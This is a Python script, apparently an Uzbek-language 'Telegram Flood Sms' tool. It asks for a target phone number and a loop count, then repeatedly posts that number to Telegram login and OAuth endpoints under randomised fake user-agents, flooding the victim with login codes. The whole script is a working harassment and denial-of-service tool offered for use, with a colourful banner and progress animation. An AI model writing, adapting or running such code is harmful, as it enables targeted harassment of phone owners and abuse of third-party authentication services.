import requests
import fake_useragent
import pyfiglet
from termcolor import colored
import time
import sys

# Chiroyli yuklanish (loading) animatsiyasi funksiyasi
def loading_animation(duration=3):
animation = [
"[ ■□□□□□□□□□ ] 10%", "[ ■■□□□□□□□□ ] 20%",
"[ ■■■□□□□□□□ ] 30%", "[ ■■■■□□□□□□ ] 40%",
"[ ■■■■■□□□□□ ] 50%", "[ ■■■■■■□□□□ ] 60%",
"[ ■■■■■■■□□□ ] 70%", "[ ■■■■■■■■□□ ] 80%",
"[ ■■■■■■■■■□ ] 90%", "[ ■■■■■■■■■■ ] 100%"
]
print(colored("\n[+] Tizim ishga tushmoqda, iltimos kuting...", "yellow"))

# Har bir qadamda animatsiyani bitta qatorda yangilab ko'rsatish
for char in animation:
sys.stdout.write(f"\r{colored(char, 'green')}")
sys.stdout.flush()
time.sleep(duration / len(animation))
print(colored("\n[✓] Tizim tayyor!\n", "green"))

# Banner qismi
ascii_banner = pyfiglet.figlet_format("Telegram Flood Sms")
colored_banner = colored(ascii_banner, color='red')
print(colored_banner)
print(colored("Manba: @aslam_cik", 'red'))

# Animatsiyani ishga tushiramiz
loading_animation(2)  # 2 soniya davom etadi

# Foydalanuvchidan ma'lumot olish
number = input("Telefon raqamni kiriting (masalan, +998901234567): ")
try:
loops = int(input("Sikllar sonini kiriting: "))
except ValueError:
print(colored("Iltimos, faqat son kiriting!", "red"))
exit()

count = 0
print(colored("\n[>] Jarayon boshlandi...", "yellow"))

try:
for i in range(loops):
user = fake_useragent.UserAgent().random
headers = {
'user-agent': user,
'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
}

payload = {'phone': number}

# So'rovlarni yuborish
requests.post('https://translations.telegram.org/auth/request', headers=headers, data=payload)
requests.post('https://my.telegram.org/auth/send_password', headers=headers, data=payload)
requests.post('https://oauth.telegram.org/auth/request?bot_id=1852523856&origin=https%3A%2F%2Fcabinet.presscode.app', headers=headers, data=payload)
requests.post('https://oauth.telegram.org/auth/request?bot_id=1093384146&origin=https%3A%2F%2Foff-bot.ru', headers=headers, data=payload)
requests.post('https://oauth.telegram.org/auth/request?bot_id=466141824&origin=https%3A%2F%2Fmipped.com', headers=headers, data=payload)
requests.post('https://oauth.telegram.org/auth/request?bot_id=5463728243&origin=https%3A%2F%2Fwww.spot.uz', headers=headers, data=payload)
requests.post('https://oauth.telegram.org/auth/request?bot_id=1733143901&origin=https%3A%2F%2Ftbiz.pro', headers=headers, data=payload)

count += 1

# Har bir sikl tugaganda dinamik spinner (aylanuvchi) belgi ko'rsatish
sys.stdout.write(f"\r{colored('[+]', 'cyan')} Sikl {count} muvaffaqiyatli bajarildi...")
sys.stdout.flush()

print(colored(f"\n\n[✓] Barcha {count} ta sikl muvaffaqiyatli yakunlandi!", 'green'))

except Exception as e:
print(colored(f"\n! Xatolik yuz berdi: {e}", 'red'))
